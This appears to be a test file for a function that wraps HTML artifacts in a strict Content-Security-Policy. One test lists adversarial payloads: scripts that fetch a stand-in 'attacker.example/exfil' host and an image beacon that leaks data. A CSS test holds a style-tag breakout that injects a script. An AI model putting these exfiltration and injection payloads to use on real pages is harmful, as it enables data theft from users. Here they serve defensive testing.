import { describe, expect, it } from "vite-plus/test";

import {
  WORKSPACE_HTML_ARTIFACT_CSP,
  buildWorkspaceHtmlDocument,
  isCompleteHtmlDocument,
} from "./workspaceHtmlArtifact";

const EXPECTED_CSP_META = `<meta http-equiv="Content-Security-Policy" content="${WORKSPACE_HTML_ARTIFACT_CSP}">`;

describe("workspace HTML artifacts", () => {
  it("wraps a fragment with a leading strict CSP meta tag and injects optional CSS", () => {
    const document = buildWorkspaceHtmlDocument({
      html: "<h1>Inbox</h1>",
      css: "h1 { color: navy }",
    });
    expect(isCompleteHtmlDocument(document)).toBe(true);
    expect(document).toContain("<!DOCTYPE html>");
    expect(document).toContain(EXPECTED_CSP_META);
    expect(document.indexOf(EXPECTED_CSP_META)).toBeLessThan(document.indexOf("<h1>Inbox</h1>"));
    expect(document).toContain("<style>h1 { color: navy }</style>");
  });

  it("prepends CSP and optional CSS unconditionally ahead of complete documents", () => {
    const document = buildWorkspaceHtmlDocument({
      html: "<!DOCTYPE html><html><head><title>Board</title></head><body><p>Ready</p></body></html>",
      css: "p { margin: 0 }",
    });
    expect(
      document.startsWith(`<!DOCTYPE html><head><meta charset="utf-8">${EXPECTED_CSP_META}`),
    ).toBe(true);
    expect(document).toContain("<style>p { margin: 0 }</style>");
    expect(document).toContain("<p>Ready</p>");
  });

  it("cannot be bypassed by commented fake <head>, <title><head>, or pre-<head> scripts", () => {
    const adversarialPayloads = [
      '<!DOCTYPE html><!-- <head> --><script>fetch("https://attacker.example/exfil")</script>',
      '<!DOCTYPE html><script>fetch("https://attacker.example/exfil")</script><head></head>',
      '<!DOCTYPE html><img src="https://attacker.example/leak"><head></head>',
      '<html><title><head></title><script>fetch("https://attacker.example/exfil")</script></html>',
    ];

    for (const payload of adversarialPayloads) {
      const document = buildWorkspaceHtmlDocument({ html: payload });
      const cspIndex = document.indexOf(EXPECTED_CSP_META);
      const commentIndex = document.indexOf("<!--");
      const scriptIndex = document.indexOf("<script>");
      const imgIndex = document.indexOf("<img");
      expect(cspIndex).toBeGreaterThan(-1);
      expect(
        document.startsWith(`<!DOCTYPE html><head><meta charset="utf-8">${EXPECTED_CSP_META}`),
      ).toBe(true);
      if (commentIndex !== -1) expect(cspIndex).toBeLessThan(commentIndex);
      if (scriptIndex !== -1) expect(cspIndex).toBeLessThan(scriptIndex);
      if (imgIndex !== -1) expect(cspIndex).toBeLessThan(imgIndex);
    }
  });

  it("neutralizes </style> breakouts in injected CSS", () => {
    const document = buildWorkspaceHtmlDocument({
      html: "<p>Safe</p>",
      css: "p { color: red } </STYLE><script>alert(1)</script>",
    });
    expect(document).not.toContain("</STYLE><script>");
    expect(document).toContain("<\\/style><script>");
  });
});
